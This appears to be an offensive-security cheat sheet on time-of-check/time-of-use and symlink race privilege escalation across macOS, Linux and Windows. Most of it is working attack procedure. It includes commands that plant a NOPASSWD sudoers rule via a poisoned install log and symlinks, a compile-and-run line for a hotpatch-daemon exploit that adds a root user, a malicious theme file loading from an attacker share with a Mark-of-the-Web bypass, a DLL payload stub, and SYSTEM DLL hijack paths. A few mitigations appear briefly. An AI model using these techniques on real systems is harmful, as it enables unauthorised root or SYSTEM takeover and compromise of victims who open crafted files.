# TOCTOU and Symlink Race Condition LPE

Priv process makes security decision (check) then acts on resource (use) in separate non-atomic steps. Attacker substitutes symlink/junction/swapped file in window → redirects priv op onto unintended target. Affects Windows (services, GP, theme loading, AV drivers), macOS (setuid scripts, priv helper tools, installer postinstall), Linux (root daemons reading `/proc`). Impact: arb file write-as-root → SYSTEM/root code exec.

## Indicators

- Priv processes (SYSTEM, root, setuid) doing file ops on paths in user-writable dirs
- Services/daemons reading path ref then acting on path in separate op (non-atomic check-then-use)
- macOS priv scripts doing `mv` on paths under `$HOME` or `~/Library/` w/o symlink validation
- Windows theme loading w/ `.msstyles` files on network paths or user-writable locations
- Linux daemons reading `/proc/$PID/exe` + `/proc/$PID/status` in separate syscalls
- AV/EDR drivers processing files in user-accessible paths (quarantine dirs, scan targets)

---

## Variant 1: macOS Privileged Script `mv` — Symlink Redirect to sudoers

Setuid-root/installer postinstall scripts often `mv` paths under user home. Script checks if path is dir, then moves w/o symlink validation → attacker controls src + dest by pre-placing symlinks. Placed symlinks redirect move to sensitive dir.

```bash
# Step 1: Inject sudo rule into /var/log/install.log
logger -p install.error $(echo -e "\r$USER ALL=(ALL) NOPASSWD: ALL")

# Step 2: Set up symlink chain
rm -rf ~/Library/<app_dir>
ln -s /var/log/install.log ~/Library/<app_dir>     # src → poisoned log
ln -s /etc/sudoers.d/ ~/Library/<app_dir>~          # dest → sudoers.d

# Step 3: Trigger privileged script
# Script executes: mv -f ~/Library/<app_dir> ~/Library/<app_dir>~
# Resolves to: mv /var/log/install.log /etc/sudoers.d/<app_dir>

# Step 4: Escalate
sudo su
# sudo parses moved log, hits injected NOPASSWD rule → root
```

```bash
find / -perm -4000 -type f 2>/dev/null  # Find setuid binaries
grep -r 'mv.*\$HOME\|mv.*\${usr_home}\|mv.*~/Library' /Applications/*/Contents/Resources/ 2>/dev/null

# Alternative destination targets:
# /etc/cron.d/              — cron jobs
# /etc/pam.d/               — PAM configuration
# /Library/LaunchDaemons/   — root-owned launch daemons (macOS)
```

---

## Variant 2: Linux `/proc` TOCTOU — Race on Privileged Hotpatch Daemon

Priv Linux daemons monitoring processes via `/proc` make auth decisions on multiple `/proc/$PID/` attrs non-atomically. Kernel provides no transactional read across `/proc/$PID/exe` + `/proc/$PID/status` — process can change EUID between reads via `exec()` on setuid-root binary.

```
1. Spawn many short-lived processes w/ argv[0] matching name daemon monitors
2. Daemon detects, reads /proc/$PID/exe (attacker binary), then /proc/$PID/status
3. Each worker races to exec() setuid binary (crontab) between reads
4. EDITOR='sleep N #' crontab -e keeps setuid process alive for EUID check
5. Race won → daemon reads attacker binary path, EUID=0 from setuid binary → exec attacker binary as root
```

Race reliably succeeds 15s–4min depending on load + daemon polling interval.

```bash
gcc -Wall -Wextra -Werror amazon-log4j-hotpatch-eop.c -o eop
sudo -u nobody ./eop  # Spawns 32 worker processes, adds r00t UID=0 on success
```

Mitigation: `pidfd_open()` (Linux 5.3+) for stable process reference; read all needed attrs atomically via single open fd sequence.

---

## Variant 3: macOS TOCTOU via Privileged Helper Tool (open/fstat Pattern)

macOS priv helper tools (XPC services) using `open()` + `fstat()` to validate file before processing → classic TOCTOU. Validation uses fd from `open()`, but next op uses path — attacker swaps benign file for symlink to sensitive path between close + reopen.

```bash
# Identify priv helpers: launchd plists w/ RunAtLoad + PrivilegedExecutable
# Look for open() -> fstat() -> read()/write() sequences in helper binaries

# Race pattern: Thread 1 creates benign_file at target_path
#              Thread 2 replaces target_path with symlink to /etc/sudoers
# Use pthread for maximum CPU contention on race window
```

---

## Variant 4: Windows Group Policy File Preference — Junction/Symlink Redirect

GP file prefs run as SYSTEM via `svchost.exe`. GPO writing files to user-writable dirs (`%APPDATA%`, `%LOCALAPPDATA%`) → pre-place junction/symlink at expected src/dest. Next GPO application → SYSTEM write follows junction into arb path.

```cmd
REM ProcMon: Process Name = svchost.exe, Operation = CreateFile, Path contains user-writable dir
gpupdate /force   REM Force GPO reapplication

REM Create directory junction (no admin required for user-owned directory)
mklink /J C:\Users\<user>\AppData\Local\GPTarget C:\Windows\System32\target
```

---

## Variant 5: Windows Theme File TOCTOU — `_vrf.dll` Race via uxtheme.dll

`uxtheme.dll` theme verification for `.msstyles` w/ `PACKTHEM_VERSION = 999` loads verification DLL (`file.msstyles_vrf.dll`) in 2 steps: verify Authenticode sig, close DLL, then `LoadLibrary`. Attacker replaces verified DLL w/ unsigned malicious between close + reload.

MotW bypassed by packaging `.theme` in `.themepack` (CAB) — extracted w/o MotW propagation.

```ini
; Malicious .theme file
[VisualStyles]
Path=\\attacker-host\share\malicious.msstyles
```

```c
/* Malicious _vrf.dll — must export VerifyThemeVersion */
BOOL WINAPI DllMain(HINSTANCE hinstDLL, DWORD fdwReason, LPVOID lpReserved) {
    if (fdwReason == DLL_PROCESS_ATTACH) {
        // Payload executes on LoadLibrary
    }
    return TRUE;
}

__declspec(dllexport) int VerifyThemeVersion(void) { return 0; }
```

```
Attack flow:
1. Create .msstyles with PACKTHEM_VERSION resource = 999
2. Prepare malicious _vrf.dll with VerifyThemeVersion export
3. Host on network share — serve signed DLL on first request, malicious on second
4. Package .theme in .themepack (CAB) to strip MotW warning
5. Victim opens .themepack → triggers DLL load as victim user
```

---

## Variant 6: Antivirus Self-Defense Driver TOCTOU — Arbitrary File Write to SYSTEM

AV/EDR drivers check file integrity (hash, sig) then perform priv op (quarantine, restore, move) on same path — separate non-atomic ops. Low-priv attacker swaps file w/ symlink between check + priv op → arb write to any path → write malicious DLL to path loaded by SYSTEM service → SYSTEM code exec.

```
DLL hijack target paths for SYSTEM services:
  C:\Windows\System32\wbem\loadperf.dll
  C:\Windows\System32\WindowsPowerShell\v1.0\Modules\<name>\<name>.dll
  C:\Windows\System32\spool\drivers\x64\3\<printer-driver>.dll
```

---

## Key Takeaways

- TOCTOU vulns structural — priv process makes check-then-use decision w/o exclusive lock; symlinks + junctions = primary primitives for race window exploitation
- Linux `/proc` non-atomic read = recurring class affecting monitoring agents, hotpatch services, container runtimes; `pidfd_open()` (Linux 5.3+) = correct fix
- macOS priv scripts doing `mv` in user home dirs = systematically auditable via `grep` on installer receipts + app resources; no race needed if both src + dest user-controlled
- Windows junction attacks vs GPO file prefs + SYSTEM services = generalized — any SYSTEM write to user-writable dir tree exploitable w/ `mklink /J`
- Windows theme TOCTOU dangerous for social engineering — `.themepack` MotW bypass = no warning; network-path delivery controls race timing w/o local fs races
